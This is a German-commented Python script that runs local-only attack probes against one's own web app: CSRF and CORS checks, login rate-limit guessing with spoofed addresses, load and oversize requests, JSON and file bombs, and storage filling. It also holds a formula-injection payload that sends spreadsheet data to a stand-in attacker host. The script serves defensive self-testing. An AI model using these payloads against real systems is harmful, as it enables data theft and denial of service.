#!/usr/bin/env python3
"""Angriffsproben gegen die eigene App, nur lokal (Fassungen 25 bis 27 und 57, docs/angriffe.md der App-Administration).

Aufruf im Repo der App, während sie lokal läuft:   python3 gemeinsam/proben/proben.py [probe …]
Proben: offen, csrf, raten, last (gegen die API), gross, koepfe (gegen das Web-Image wie in Produktion, `caddy`),
jsonbombe (ohne Anmeldung: JSON-Bombe und unlesbare Zeichen an die Anmeldung, Fassung 57),
bomben, formel, fuellen (mit einer Sitzung, meist der Demo: Bild-, XLSX- und PDF-Bomben, Formel im Export, Ablage
füllen). Was die App nicht angibt, wird übersprungen.
Angaben in fene-app.json unter „proben“ (Beispiel: gemeinsam/LIESMICH.md). Erwartet „0 Befunde“; Exit 1 sonst.

Nur gegen eigene Rechner: Ziele müssen auf 127.0.0.1/::1 oder ein privates Netz (Docker) zeigen, sonst bricht das
Werkzeug ab. Nie gegen einen Server, nie gegen Produktion. Nur Standardbibliothek.
"""

from __future__ import annotations

import concurrent.futures
import csv
import http.client
import io
import ipaddress
import json
import os
import random
import re
import shutil
import socket
import string
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from email.message import Message
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "pruefen"))
import fene  # noqa: E402

sys.path.insert(0, str(Path(__file__).resolve().parent))
import bomben as bombs  # noqa: E402

# raten und last zuletzt: sie können die eigene Adresse 15 Minuten sperren; fuellen davor, es füllt die Ablage
PROBES = ("offen", "csrf", "koepfe", "gross", "jsonbombe", "bomben", "formel", "fuellen", "raten", "last")
EXTRA: dict[str, str] = {}  # „kopf“ aus den Angaben, an jeder Anfrage (z. B. Host der Demo)
FAKE_ID = "00000000-0000-0000-0000-000000000000"
EVIL = "https://angreifer.example"


class NotLocal(SystemExit):
    pass


def local_only(url: str) -> None:
    host = urllib.parse.urlsplit(url).hostname or ""
    try:
        addrs = {a[4][0] for a in socket.getaddrinfo(host, None)}
    except OSError as exc:
        raise NotLocal(f"{url}: Name nicht auflösbar ({exc})") from exc
    for a in addrs:
        ip = ipaddress.ip_address(a.split("%")[0])
        if not (ip.is_loopback or ip.is_private) or ip.is_global:
            raise NotLocal(f"{url} zeigt auf {ip} – Proben nur gegen den eigenen Rechner oder ein Docker-Netz")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):  # noqa: ANN002, ANN003
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def call(url: str, method: str = "GET", body: bytes | None = None, headers: dict | None = None,
         timeout: float = 30) -> tuple[int, Message, bytes]:  # fmt: skip
    req = urllib.request.Request(url, data=body, method=method, headers=EXTRA | (headers or {}))
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.headers, r.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, exc.read()


def rand_ip() -> str:
    return f"198.51.100.{random.randint(1, 254)}" if random.random() < 0.5 else f"203.0.113.{random.randint(1, 254)}"


def login_body(cfg: dict, user: str, n: int) -> bytes:
    raw = json.dumps(cfg["anmeldung"]["body"]).replace("{user}", user).replace("{n}", str(n))
    return raw.encode()


def json_headers(cfg: dict, **extra: str) -> dict:
    h = {"Content-Type": "application/json"}
    if cfg.get("schutzkopf"):
        h[cfg["schutzkopf"]] = "1"
    return h | extra


# --- Proben ----------------------------------------------------------------------------------------------------
def offen(cfg: dict) -> list[str]:
    """Jeder Endpunkt aus der OpenAPI ohne Anmeldung: nur die erlaubten antworten mit 2xx, keiner mit 5xx."""
    api = cfg["api"].rstrip("/")
    status, _, raw = call(api + cfg.get("openapi", "/openapi.json"))
    if status != 200:
        return [f"OpenAPI nicht abrufbar ({status}) – läuft die App lokal in der Entwicklung?"]
    spec = json.loads(raw)
    allowed = set(cfg.get("offen", []))
    out, n = [], 0
    prefix = urllib.parse.urlsplit(api).path
    for path, ops in spec.get("paths", {}).items():
        rel = path.removeprefix(prefix)
        for method in ops:
            if method not in ("get", "post", "put", "patch", "delete"):
                continue
            url = api + "".join(FAKE_ID if p.startswith("{") else p for p in _split(rel))
            body = b"{}" if method in ("post", "put", "patch") else None
            status, _, _ = call(url, method.upper(), body, json_headers(cfg))
            n += 1
            if status >= 500:
                out.append(f"{method.upper()} {rel}: {status} ohne Anmeldung")
            elif 200 <= status < 300 and rel not in allowed:
                out.append(f"{method.upper()} {rel}: {status} ohne Anmeldung (nicht in „offen“)")
    return out or [f"✓ {n} Aufrufe, nur erlaubte antworten"]


def _split(path: str) -> list[str]:
    parts, cur = [], ""
    for ch in path:
        if ch == "{":
            parts.append(cur)
            cur = "{"
        elif ch == "}":
            parts.append(cur + "}")
            cur = ""
        else:
            cur += ch
    return [*parts, cur]


def raten(cfg: dict) -> list[str]:
    """Falsche Passwörter: von einer Adresse spätestens nach „adresse“ Versuchen 429, für ein Konto mit wechselnden
    Adressen spätestens nach „konto“ Versuchen (Bremse je Adresse und je Konto, Angaben unter anmeldung.bremse)."""
    b = cfg["anmeldung"].get("bremse", {})
    per_ip, per_account = int(b.get("adresse", 8)), int(b.get("konto", 40))
    ip, user = rand_ip(), _rand_user()
    out = [_until_429(cfg, "Adresse", per_ip, lambda: (_rand_user(), ip))]
    konto = _until_429(cfg, "Konto", per_account, lambda: (user, rand_ip()))
    # nicht unterscheidbar nur, wenn die Grenze je Adresse die engere ist und schon sie gegriffen haben kann
    if per_ip < per_account and konto.startswith("✓") and int(konto.split("nach ")[1].split()[0]) <= per_ip:
        konto = "übersprungen: je Konto nicht prüfbar – die API übernimmt X-Forwarded-For von hier nicht"
    return [*out, konto]


def _rand_user() -> str:
    return "probe-" + "".join(random.choices(string.ascii_lowercase, k=8))


def _until_429(cfg: dict, label: str, limit: int, who) -> str:  # noqa: ANN001 – who() → (Konto, Adresse)
    url = cfg["api"].rstrip("/") + cfg["anmeldung"]["pfad"]
    for n in range(1, limit + 5):
        user, ip = who()
        status, _, _ = call(url, "POST", login_body(cfg, user, n), json_headers(cfg, **{"X-Forwarded-For": ip}))
        if status == 429 and n == 1 and label == "Adresse":
            return "übersprungen: je Adresse schon gesperrt (frühere Probe) – API neu starten oder 15 Minuten warten"
        if status == 429:
            if n - 1 <= limit:
                return f"✓ je {label}: 429 nach {n - 1} Fehlversuchen"
            return f"je {label}: 429 erst nach {n - 1} (Grenze {limit})"
        if 200 <= status < 300:
            return f"je {label}: Anmeldung mit falschem Passwort angenommen ({status})"
    return f"je {label}: {limit + 4} Fehlversuche ohne 429"


def csrf(cfg: dict) -> list[str]:
    """Schreibende Anfrage ohne Schutzkopf → 403; Vorabanfrage einer fremden Herkunft wird nicht freigegeben."""
    out = []
    url = cfg["api"].rstrip("/") + cfg["anmeldung"]["pfad"]
    if cfg.get("schutzkopf"):
        status, _, _ = call(url, "POST", login_body(cfg, "probe-csrf", 0), {"Content-Type": "application/json"})
        if status != 403:
            out.append(f"POST ohne {cfg['schutzkopf']}: {status} statt 403")
    status, h, _ = call(url, "OPTIONS", None, {"Origin": EVIL, "Access-Control-Request-Method": "POST",
                                               "Access-Control-Request-Headers": "content-type"})  # fmt: skip
    allow = {k.lower(): v for k, v in h.items()}.get("access-control-allow-origin", "")
    if allow in (EVIL, "*"):
        out.append(f"Vorabanfrage von {EVIL}: Access-Control-Allow-Origin {allow}")
    return out or ["✓ ohne Schutzkopf 403, fremde Herkunft nicht freigegeben"]


def last(cfg: dict) -> list[str]:
    """40 gleichzeitige falsche Anmeldungen mit zufälligen Konten: nur 401/403/429, die API bleibt stehen."""
    url = cfg["api"].rstrip("/") + cfg["anmeldung"]["pfad"]
    box = cfg.get("container")
    before = _container(box)

    def one(n: int) -> int:
        user = _rand_user()
        try:
            return call(url, "POST", login_body(cfg, user, n), json_headers(cfg, **{"X-Forwarded-For": rand_ip()}),
                        timeout=60)[0]  # fmt: skip
        except OSError:
            return 0

    with concurrent.futures.ThreadPoolExecutor(max_workers=40) as pool:
        codes = list(pool.map(one, range(40)))
    out = []
    bad = sorted({c for c in codes if c == 0 or c >= 500})
    if bad:
        out.append(f"Antworten {bad} bei 40 gleichzeitigen Anmeldungen (0 = Verbindung abgebrochen)")
    after = _container(box)
    if before and after and (after != before):
        out.append(f"Container {box}: vorher {before}, nachher {after} (Neustart oder Speichergrenze)")
    seen = ", ".join(f"{c}×{codes.count(c)}" for c in sorted(set(codes)))
    if not out and set(codes) == {429}:
        return [f"übersprungen: {seen} – Adresse schon gesperrt, keine Passwortprüfung unter Last (API neu starten)"]
    return out or [f"✓ {seen}" + (f", {box} ohne Neustart" if before else "")]


def _container(name: str | None) -> str:
    if not name or not shutil.which("docker"):
        return ""
    r = subprocess.run(["docker", "inspect", "-f", "{{.RestartCount}} {{.State.OOMKilled}} {{.State.StartedAt}}", name],
                       capture_output=True, text=True, check=False)  # fmt: skip
    return r.stdout.strip()


def _caddy(cfg: dict) -> tuple[str, str]:
    """(Adresse, Grund zum Überspringen) des lokal gestarteten Caddy der App (Befehl in gemeinsam/LIESMICH.md)."""
    base = cfg.get("caddy")
    if not base:
        return "", "übersprungen: kein „caddy“ angegeben"
    u = urllib.parse.urlsplit(base)
    try:
        socket.create_connection((u.hostname, u.port or 80), timeout=3).close()
    except OSError:
        return "", f"übersprungen: Caddy auf {base} läuft nicht (Befehl in gemeinsam/LIESMICH.md)"
    return base, ""


def gross(cfg: dict) -> list[str]:
    """Anfrage über der Grenze des Caddy der App (max_anfrage_mb + 20 MB) ohne Anmeldung → 413, nicht angenommen."""
    base, skip = _caddy(cfg)
    if skip:
        return [skip]
    size = (int(cfg.get("max_anfrage_mb", 150)) + 20) * 1024 * 1024
    u = urllib.parse.urlsplit(base)
    path = urllib.parse.urlsplit(cfg["api"]).path.rstrip("/") + cfg["anmeldung"]["pfad"]
    conn = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=60)
    sent = 0
    try:
        conn.putrequest("POST", path, skip_host=any(k.lower() == "host" for k in EXTRA))  # ein Host-Kopf
        conn.putheader("Content-Type", "application/json")
        conn.putheader("Content-Length", str(size))
        for k, v in EXTRA.items():
            conn.putheader(k, v)
        if cfg.get("schutzkopf"):
            conn.putheader(cfg["schutzkopf"], "1")
        conn.endheaders()
        chunk = b" " * (1024 * 1024)
        while sent < size:
            conn.send(chunk)
            sent += len(chunk)
    except OSError:
        pass  # Caddy schließt nach 413 – erwartet
    try:
        status = conn.getresponse().status
    except (OSError, http.client.HTTPException):
        status = 0
    finally:
        conn.close()
    mb = sent // (1024 * 1024)
    if status == 413:
        return [f"✓ 413 (gesendet bis zum Abbruch: {mb} MB)"]
    if status == 0 and sent < size:
        return [f"✓ Verbindung nach {mb} MB getrennt"]
    return [f"{size // (1024 * 1024)} MB angenommen bis zur API (Antwort {status}) – Grenze im Caddyfile fehlt"]


def _senden(url: str, body: bytes, headers: dict) -> int:
    """POST, auch wenn der Server früh antwortet und schließt (413 vor dem Ende des Körpers); 0 ohne Antwort."""
    u = urllib.parse.urlsplit(url)
    conn = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=60)
    try:
        conn.putrequest("POST", u.path, skip_host=any(k.lower() == "host" for k in EXTRA))
        for k, v in {**EXTRA, **headers, "Content-Length": str(len(body))}.items():
            conn.putheader(k, v)
        conn.endheaders()
        try:
            conn.send(body)
        except OSError:
            pass  # früh geschlossen – die Antwort steht trotzdem an
        return conn.getresponse().status
    except (OSError, http.client.HTTPException):
        return 0
    finally:
        conn.close()


def jsonbombe(cfg: dict) -> list[str]:
    """JSON-Bombe (5 MB `{}`-Liste) und unlesbare Zeichen an die Anmeldung ohne Konto (Fassung 57, gemeinsam/schutz.py):
    413 bzw. 400, nie 5xx, die API ohne Neustart. Vorher brachte eine einzige solche Anfrage jede App zum Absturz."""
    base = _caddy(cfg)[0] or cfg["api"].rsplit("/api/", 1)[0]
    url = base.rstrip("/") + urllib.parse.urlsplit(cfg["api"]).path.rstrip("/") + cfg["anmeldung"]["pfad"]
    feld = next(iter(cfg["anmeldung"]["body"]))
    box = cfg.get("container")
    before = _container(box)
    gut = json.loads(login_body(cfg, _rand_user(), 1))
    falle = [("Bombe 5 MB", b'{"' + feld.encode() + b'":[' + b",".join([b"{}"] * 1_600_000) + b"]}", 413)]
    for zeichen in ("\ud800", "\x00"):
        falle.append((ascii(zeichen), json.dumps({**gut, feld: "a" + zeichen}).encode(), 400))
    out = []
    for name, body, soll in falle:
        status = _senden(url, body, json_headers(cfg, **{"X-Forwarded-For": rand_ip()}))
        if status != soll:
            out.append(f"{name}: Antwort {status} statt {soll} (gemeinsam/schutz.py eingebunden?)")
    after = _container(box)
    if before and after and after != before:
        out.append(f"Container {box}: vorher {before}, nachher {after} (Neustart oder Speichergrenze)")
    return out or ["✓ Bombe 413, \\ud800 und \\x00 400" + (f", {box} ohne Neustart" if before else "")]


def koepfe(cfg: dict) -> list[str]:
    """Sicherheitsköpfe des Web-Images wie in Produktion."""
    base, skip = _caddy(cfg)
    if skip:
        return [skip]
    status, h, _ = call(base.rstrip("/") + "/")
    if not 200 <= status < 300:
        return [f"Startseite antwortet {status} – Köpfe nur mit vollständigem Web-Image prüfbar"]
    h = {k.lower(): v for k, v in h.items()}
    out = []
    csp = h.get("content-security-policy", "")
    if not csp:
        out.append("Content-Security-Policy fehlt")
    if "frame-ancestors" not in csp and h.get("x-frame-options", "").upper() not in ("DENY", "SAMEORIGIN"):
        out.append("weder frame-ancestors noch X-Frame-Options")
    if h.get("x-content-type-options", "").lower() != "nosniff":
        out.append("X-Content-Type-Options: nosniff fehlt")
    if "strict-transport-security" not in h:
        out.append("Strict-Transport-Security fehlt")
    if "server" in h:
        out.append(f"Server-Kopf verrät die Software ({h['server']})")
    return out or ["✓ CSP, Rahmen, nosniff, HSTS, kein Server-Kopf"]


# --- Inhalte (Fassung 26): mit Sitzung ------------------------------------------------------------------------
FORMULA = '=HYPERLINK("https://angreifer.example/?d="&A1,"Details")'
_SESSION: dict[str, str] = {}


def session(cfg: dict) -> str:
    """Cookie einer Sitzung: FENE_PROBE_COOKIE, sonst Anmeldung nach „sitzung“ (meist die Demo); "" ohne."""
    if "cookie" not in _SESSION:
        _SESSION["cookie"] = os.environ.get("FENE_PROBE_COOKIE", "")
        login = cfg.get("sitzung")
        if not _SESSION["cookie"] and login:
            body = json.dumps(login.get("body", {})).encode()
            status, h, _ = call(cfg["api"].rstrip("/") + login["pfad"], "POST", body, json_headers(cfg))
            cookies = [c.split(";", 1)[0] for c in (h.get_all("Set-Cookie") or [])]
            _SESSION["cookie"] = "; ".join(cookies) if 200 <= status < 300 else ""
            _SESSION["fehler"] = "" if cookies else f"Anmeldung nach „sitzung“: {status}, kein Cookie"
    return _SESSION["cookie"]


def _authed(cfg: dict, **extra: str) -> dict:
    h = {"Cookie": session(cfg), **extra}
    if cfg.get("schutzkopf"):
        h[cfg["schutzkopf"]] = "1"
    return h


def _multipart(target: dict, file: tuple[str, str, bytes]) -> tuple[bytes, str]:
    boundary = "fene" + "".join(random.choices(string.ascii_lowercase + string.digits, k=24))
    parts = []
    for k, v in (target.get("felder") or {}).items():
        parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
    name, ctype, data = file
    head = (f'--{boundary}\r\nContent-Disposition: form-data; name="{target.get("feld", "file")}"; '
            f'filename="{name}"\r\nContent-Type: {ctype}\r\n\r\n')  # fmt: skip
    parts += [head.encode(), data, f"\r\n--{boundary}--\r\n".encode()]
    return b"".join(parts), f"multipart/form-data; boundary={boundary}"


def _upload(cfg: dict, target: dict, file: tuple[str, str, bytes]) -> tuple[int, float]:
    # „roh“ (Fassung 27): die Datei selbst als Rumpf mit ihrem Inhaltstyp statt eines Formulars
    body, ctype = (file[2], file[1]) if target.get("roh") else _multipart(target, file)
    url = cfg["api"].rstrip("/") + target["pfad"]
    start = time.monotonic()
    try:
        status = call(url, target.get("methode", "POST"), body, _authed(cfg, **{"Content-Type": ctype}), 90)[0]
    except OSError:
        status = 0
    return status, time.monotonic() - start


def _no_session(cfg: dict) -> str:
    if session(cfg):
        return ""
    return "übersprungen: keine Sitzung (" + (_SESSION.get("fehler") or "„sitzung“ oder FENE_PROBE_COOKIE") + ")"


def bomben(cfg: dict) -> list[str]:
    """Jede Bombe an jede angegebene Stelle zum Hochladen: abgewiesen (4xx) in unter 30 s, API ohne Neustart."""
    targets = cfg.get("hochladen") or []
    if not targets:
        return ["übersprungen: kein „hochladen“ angegeben"]
    if skip := _no_session(cfg):
        return [skip]
    out, made = [], {}
    for t in targets:
        for kind in t.get("arten", []):
            if (control := _control(cfg, t, kind)) is not None:
                out.append(control)
                continue
            for make in bombs.ARTEN[kind]:
                file = made.setdefault(make.__name__, make())
                before = _container(cfg.get("container"))
                status, secs = _upload(cfg, t, file)
                after = _container(cfg.get("container"))
                what = f"{t.get('name', t['pfad'])} ← {file[0]} ({len(file[2]) // 1024} KB): {status} in {secs:.1f} s"
                if before != after:
                    out.append(f"{what}, Container neu gestartet oder Speichergrenze")
                elif status in (401, 403):
                    out.append(f"{what} – nicht aussagekräftig (Sitzung, Rolle oder Schutzkopf fehlt)")
                elif t.get("oeffnet") is False and 200 <= status < 300 and secs <= 30:
                    out.append(f"✓ {what} – gespeichert, nicht geöffnet (Grenze der Ablage prüft „fuellen“)")
                elif not 400 <= status < 500:
                    out.append(f"{what} – " + ("angenommen" if 200 <= status < 300 else "nicht sauber abgewiesen"))
                elif secs > 30:
                    out.append(f"{what} – zu langsam abgewiesen")
                else:
                    out.append(f"✓ {what}")
    return out


def _control(cfg: dict, target: dict, kind: str) -> str | None:
    """Befund, wenn die Stelle schon eine harmlose Datei dieser Art abweist (dann sagt die Bombe nichts)."""
    make = bombs.HARMLOS.get(kind)
    if make is None:
        return None
    status, _ = _upload(cfg, target, make())
    if 200 <= status < 300:
        return None
    return (f"{target.get('name', target['pfad'])}: auch eine harmlose Datei ({kind}) abgewiesen ({status}) – "
            "Angaben prüfen (roh, feld, Rolle), sonst sagt die Probe nichts")  # fmt: skip


def fuellen(cfg: dict) -> list[str]:
    """Ablage füllen: Dateien zu „mb“ MB, bis die App abweist; spätestens nach „grenze_mb“ (Obergrenze, Fassung 18)."""
    f = cfg.get("fuellen")
    if not f:
        return ["übersprungen: kein „fuellen“ angegeben"]
    if skip := _no_session(cfg):
        return [skip]
    mb, limit = int(f.get("mb", 15)), int(f["grenze_mb"])
    file, total = bombs.platzhalter(mb), 0
    while total <= limit + mb:
        status, _ = _upload(cfg, f, file)
        if status in (401, 403) or status == 0 or status >= 500:
            return [f"Hochladen nach {total} MB: {status} – nicht aussagekräftig oder abgestürzt"]
        if not 200 <= status < 300:
            return [f"✓ nach {total} MB abgewiesen ({status}), Grenze {limit} MB – Ablage danach zurücksetzen"]
        total += mb
    return [f"{total} MB angenommen, Grenze {limit} MB – Obergrenze fehlt"]


def formel(cfg: dict) -> list[str]:
    """Text mit Formel eintragen, Export abrufen: dort nur als Text, nie als Formel (Fassung 17)."""
    entries = cfg.get("formel") or []
    if not entries:
        return ["übersprungen: kein „formel“ angegeben"]
    if skip := _no_session(cfg):
        return [skip]
    api, out = cfg["api"].rstrip("/"), []
    for e in entries:
        put = e["eintragen"]
        body = json.dumps(put["body"]).replace("{formel}", json.dumps(FORMULA)[1:-1]).encode()
        status, _, _ = call(
            api + put["pfad"], put.get("methode", "POST"), body, _authed(cfg, **{"Content-Type": "application/json"})
        )
        if not 200 <= status < 300:
            out.append(f"{put['pfad']}: Eintragen {status}")
            continue
        status, _, data = call(api + e["abrufen"], "GET", None, _authed(cfg), 60)
        if status != 200:
            out.append(f"{e['abrufen']}: Abrufen {status}")
            continue
        out.append(_formula_verdict(e["abrufen"], e.get("art", "xlsx"), data))
    return out


def _formula_verdict(where: str, kind: str, data: bytes) -> str:
    if kind == "csv":
        text = data.decode("utf-8-sig", errors="replace")
        cells = [c for row in csv.reader(io.StringIO(text), delimiter=";" if ";" in text else ",") for c in row]
        hits = [c for c in cells if "angreifer.example" in c]
        bad = [c for c in hits if c[:1] in ("=", "+", "-", "@")]
    else:
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            xml = [z.read(n).decode("utf-8", "replace") for n in z.namelist() if n.startswith("xl/")]
        hits = [x for x in xml if "angreifer.example" in x]
        bad = [x for x in xml if re.search(r"<f[ >][^<]*angreifer\.example", x)]
    if not hits:
        return f"{where}: eingetragener Text nicht im Export – Angaben unter „formel“ prüfen"
    return f"{where}: Formel steht als Formel im Export" if bad else f"✓ {where}: Formel nur als Text"


RESERVED = ("user", "n", "formel")


def _pick(data: object, path: str) -> object:
    """Wert aus JSON nach „a.0.b“; „[x=]“ wählt das erste Element einer Liste, dessen x leer ist."""
    for part in filter(None, path.split(".")):
        if part.startswith("[") and part.endswith("=]"):
            key = part[1:-2]
            data = next(e for e in data if not e.get(key))  # type: ignore[union-attr]
        elif isinstance(data, list):
            data = data[int(part)]
        else:
            data = data[part]  # type: ignore[index]
    return data


def fill_values(cfg: dict) -> dict:
    """Platzhalter aus „werte“ (Fassung 27) in den übrigen Angaben ersetzen, der Reihe nach: {"pfad", "feld"}
    liest nach der Anmeldung (frühere Werte dürfen im Pfad stehen), {"zeit": "%Y-%m"} ist das heutige Datum."""
    values = cfg.get("werte") or {}
    if not values or not session(cfg):
        return cfg
    got: dict[str, str] = {}
    for name, spec in values.items():
        if "zeit" in spec:
            got[name] = time.strftime(spec["zeit"])
            continue
        path = spec["pfad"]
        for k, v in got.items():
            path = path.replace("{" + k + "}", v)
        status, _, raw = call(cfg["api"].rstrip("/") + path, "GET", None, _authed(cfg))
        if status != 200:
            raise ValueError(f"„werte“ {name}: GET {path} → {status}")
        got[name] = str(_pick(json.loads(raw), spec.get("feld", "")))
    text = json.dumps({k: v for k, v in cfg.items() if k != "werte"})
    for k, v in got.items():
        if k not in RESERVED:
            text = text.replace("{" + k + "}", json.dumps(v)[1:-1])
    return json.loads(text)


def main(argv: list[str]) -> int:
    cfg = fene.config().get("proben")
    if not cfg:
        print("fene-app.json: „proben“ fehlt (Beispiel in gemeinsam/LIESMICH.md)")
        return 2
    chosen = argv or list(PROBES)
    unknown = [p for p in chosen if p not in PROBES]
    if unknown:
        print(f"unbekannte Probe {unknown}; möglich: {', '.join(PROBES)}")
        return 2
    EXTRA.update(cfg.get("kopf") or {})
    try:
        for url in filter(None, (cfg.get("api"), cfg.get("caddy"))):
            local_only(url)
    except NotLocal as exc:
        print(f"Abbruch: {exc}")
        return 2
    if cfg.get("werte") and {"bomben", "formel", "fuellen"} & set(chosen):
        try:
            cfg = fill_values(cfg)
        except (OSError, KeyError, ValueError, IndexError, StopIteration) as exc:
            print(f"Abbruch: Platzhalter aus „werte“ nicht lesbar: {type(exc).__name__}: {exc}")
            return 2
    findings = 0
    for name in chosen:
        try:
            lines = globals()[name](cfg)
        except (OSError, KeyError, ValueError, zipfile.BadZipFile) as exc:
            lines = [f"Probe nicht ausführbar: {type(exc).__name__}: {exc}"]
        for line in lines:
            ok = line.startswith(("✓", "übersprungen"))
            findings += not ok
            print(f"{name:7} {'' if ok else '✗ '}{line}", flush=True)
    print(f"{findings} Befunde")
    return 1 if findings else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
